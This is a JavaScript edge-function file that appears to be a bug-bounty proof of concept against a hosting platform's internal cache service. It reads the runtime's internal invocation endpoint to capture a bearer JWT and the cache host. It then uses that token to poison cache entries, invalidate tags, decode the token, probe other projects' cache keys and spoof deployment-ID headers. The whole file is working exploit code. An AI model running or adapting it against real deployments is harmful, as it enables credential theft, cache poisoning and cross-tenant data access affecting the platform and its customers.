export const config = { runtime: 'edge' };

export default async function handler(request) {
  const url = new URL(request.url);
  const action = url.searchParams.get('action') || 'readwrite';
  const results = {};

  let scHeaders, scHost, rawJwt;
  const invResp = await fetch('http://localhost:9001/2018-06-01/runtime/invocation/next', {
    signal: AbortSignal.timeout(5000)
  });
  const invBody = await invResp.text();
  let parsed = JSON.parse(invBody);
  let inner = typeof parsed.body === 'string' ? JSON.parse(parsed.body) : parsed;
  scHeaders = JSON.parse(inner.headers['x-vercel-sc-headers']);
  scHost = inner.headers['x-vercel-sc-host'];
  rawJwt = scHeaders.Authorization ? scHeaders.Authorization.replace('Bearer ', '') : '';

  const cacheKey = 'ssrf-poc-readback';
  const cacheUrl = 'https://' + scHost + '/v1/suspense-cache/' + cacheKey;

  if (action === 'readwrite' || action === 'write') {
    const writeResp = await fetch(cacheUrl, {
      method: 'POST',
      headers: {
        'Authorization': scHeaders.Authorization,
        'Content-Type': 'application/octet-stream',
        'x-vercel-cache-item-name': cacheKey,
        'x-vercel-cache-tags': '_N_T_ssrf-poc',
        'x-vercel-sc-runtime-cache': '1',
      },
      body: 'SSRF_POC_CACHE_POISONING_PROOF_' + Date.now(),
      signal: AbortSignal.timeout(5000)
    });
    results.write = { status: writeResp.status };
  }

  if (action === 'readwrite' || action === 'read') {
    const readResp = await fetch(cacheUrl, {
      headers: {
        'Authorization': scHeaders.Authorization,
        'x-vercel-sc-runtime-cache': '1',
      },
      signal: AbortSignal.timeout(5000)
    });
    const readHeaders = {};
    readResp.headers.forEach(function(v, k) { readHeaders[k] = v; });
    const readBody = await readResp.text();
    results.read = { status: readResp.status, headers: readHeaders, body: readBody.slice(0, 2000) };
  }

  if (action === 'readwrite' || action === 'invalidate') {
    const invalidResp = await fetch('https://' + scHost + '/v1/suspense-cache/revalidate?tags=_N_T_/,_N_T_layout,_N_T_page', {
      method: 'POST',
      headers: { 'Authorization': scHeaders.Authorization },
      signal: AbortSignal.timeout(5000)
    });
    const invBody2 = await invalidResp.text();
    results.invalidate = { status: invalidResp.status, body: invBody2 };
  }

  if (action === 'decode') {
    try {
      var parts = rawJwt.split('.');
      var header = JSON.parse(atob(parts[0].replace(/-/g, '+').replace(/_/g, '/')));
      var payload = JSON.parse(atob(parts[1].replace(/-/g, '+').replace(/_/g, '/')));
      results.jwt = { header: header, payload: payload, sig_len: parts[2] ? parts[2].length : 0 };
    } catch (e) {
      results.jwt = { error: e.message, raw_prefix: rawJwt.slice(0, 100) };
    }
  }

  if (action === 'scope_test') {
    var testKeys = ['hunter3-scope-own', '/', '/about', '/index', '/_next/data/build-id/index.json', '__rsc__/', '__rsc__/about'];
    results.write_tests = {};
    results.read_tests = {};
    for (var i = 0; i < testKeys.length; i++) {
      var key = testKeys[i];
      try {
        var wr = await fetch('https://' + scHost + '/v1/suspense-cache/' + encodeURIComponent(key), {
          method: 'POST',
          headers: {
            'Authorization': scHeaders.Authorization,
            'Content-Type': 'application/octet-stream',
            'x-vercel-cache-item-name': key,
            'x-vercel-cache-tags': '_N_T_hunter3-scope-test',
            'x-vercel-sc-runtime-cache': '1',
          },
          body: 'H3_SCOPE_' + key + '_' + Date.now(),
          signal: AbortSignal.timeout(5000)
        });
        results.write_tests[key] = { status: wr.status };
      } catch (e) {
        results.write_tests[key] = { error: e.message };
      }
    }
    for (var j = 0; j < testKeys.length; j++) {
      var key2 = testKeys[j];
      try {
        var rd = await fetch('https://' + scHost + '/v1/suspense-cache/' + encodeURIComponent(key2), {
          headers: {
            'Authorization': scHeaders.Authorization,
            'x-vercel-sc-runtime-cache': '1',
          },
          signal: AbortSignal.timeout(5000)
        });
        var rdH = {};
        rd.headers.forEach(function(v, k) { rdH[k] = v; });
        var rdBody = await rd.text();
        results.read_tests[key2] = { status: rd.status, headers: rdH, body: rdBody.slice(0, 500) };
      } catch (e) {
        results.read_tests[key2] = { error: e.message };
      }
    }
  }

  if (action === 'cross_read') {
    var foreignKeys = ['page-data-/index', 'page-data-/about', '__next_data__/index', 'rsc-/index.rsc', '_next/data/abc123/index.json'];
    results.cross_read = {};
    for (var m = 0; m < foreignKeys.length; m++) {
      var fk = foreignKeys[m];
      try {
        var frd = await fetch('https://' + scHost + '/v1/suspense-cache/' + encodeURIComponent(fk), {
          headers: {
            'Authorization': scHeaders.Authorization,
            'x-vercel-sc-runtime-cache': '1',
          },
          signal: AbortSignal.timeout(5000)
        });
        var frdH = {};
        frd.headers.forEach(function(v, k) { frdH[k] = v; });
        var frdBody = await frd.text();
        results.cross_read[fk] = { status: frd.status, headers: frdH, body_len: frdBody.length, body_preview: frdBody.slice(0, 300) };
      } catch (e) {
        results.cross_read[fk] = { error: e.message };
      }
    }
  }

  if (action === 'tag_scope') {
    try {
      await fetch('https://' + scHost + '/v1/suspense-cache/h3-tag-test', {
        method: 'POST',
        headers: {
          'Authorization': scHeaders.Authorization,
          'Content-Type': 'application/octet-stream',
          'x-vercel-cache-item-name': 'h3-tag-test',
          'x-vercel-cache-tags': '_N_T_h3-tag-A,_N_T_h3-tag-B',
          'x-vercel-sc-runtime-cache': '1',
        },
        body: 'TAG_TEST_' + Date.now(),
        signal: AbortSignal.timeout(5000)
      });
    } catch (e) {}
    var tagTests = ['_N_T_/', '_N_T_layout', '_N_T_page', '_N_T_h3-tag-A'];
    results.tag_invalidation = {};
    for (var t = 0; t < tagTests.length; t++) {
      var tags = tagTests[t];
      try {
        var inv2 = await fetch('https://' + scHost + '/v1/suspense-cache/revalidate?tags=' + encodeURIComponent(tags), {
          method: 'POST',
          headers: { 'Authorization': scHeaders.Authorization },
          signal: AbortSignal.timeout(5000)
        });
        var inv2H = {};
        inv2.headers.forEach(function(v, k) { inv2H[k] = v; });
        var inv2Body = await inv2.text();
        results.tag_invalidation[tags] = { status: inv2.status, headers: inv2H, body: inv2Body.slice(0, 500) };
      } catch (e) {
        results.tag_invalidation[tags] = { error: e.message };
      }
    }
    try {
      var checkRd = await fetch('https://' + scHost + '/v1/suspense-cache/h3-tag-test', {
        headers: { 'Authorization': scHeaders.Authorization, 'x-vercel-sc-runtime-cache': '1' },
        signal: AbortSignal.timeout(5000)
      });
      var checkH = {};
      checkRd.headers.forEach(function(v, k) { checkH[k] = v; });
      results.tag_check_after = { status: checkRd.status, headers: checkH, body: (await checkRd.text()).slice(0, 500) };
    } catch (e) {
      results.tag_check_after = { error: e.message };
    }
  }

  if (action === 'header_test') {
    var headerTests = [
      ['x-vercel-sc-deployment-id', 'dpl_fake123'],
      ['x-vercel-sc-project-id', 'prj_fake123'],
      ['x-vercel-deployment-id', 'dpl_fake123'],
      ['x-forwarded-host', 'other-project.vercel.app'],
    ];
    results.header_override = {};
    for (var h = 0; h < headerTests.length; h++) {
      var hn = headerTests[h][0];
      var hv = headerTests[h][1];
      try {
        var hdr = { 'Authorization': scHeaders.Authorization, 'x-vercel-sc-runtime-cache': '1' };
        hdr[hn] = hv;
        var hrd = await fetch('https://' + scHost + '/v1/suspense-cache/hunter3-scope-own', {
          headers: hdr,
          signal: AbortSignal.timeout(5000)
        });
        var hrdH = {};
        hrd.headers.forEach(function(v, k) { hrdH[k] = v; });
        var hrdBody = await hrd.text();
        results.header_override[hn] = { status: hrd.status, body_preview: hrdBody.slice(0, 200), resp_headers: hrdH };
      } catch (e) {
        results.header_override[hn] = { error: e.message };
      }
    }
  }

  results.scHost = scHost;
  results.runtime = 'edge';

  return new Response(JSON.stringify(results, null, 2), {
    status: 200,
    headers: { 'Content-Type': 'application/json' },
  });
}
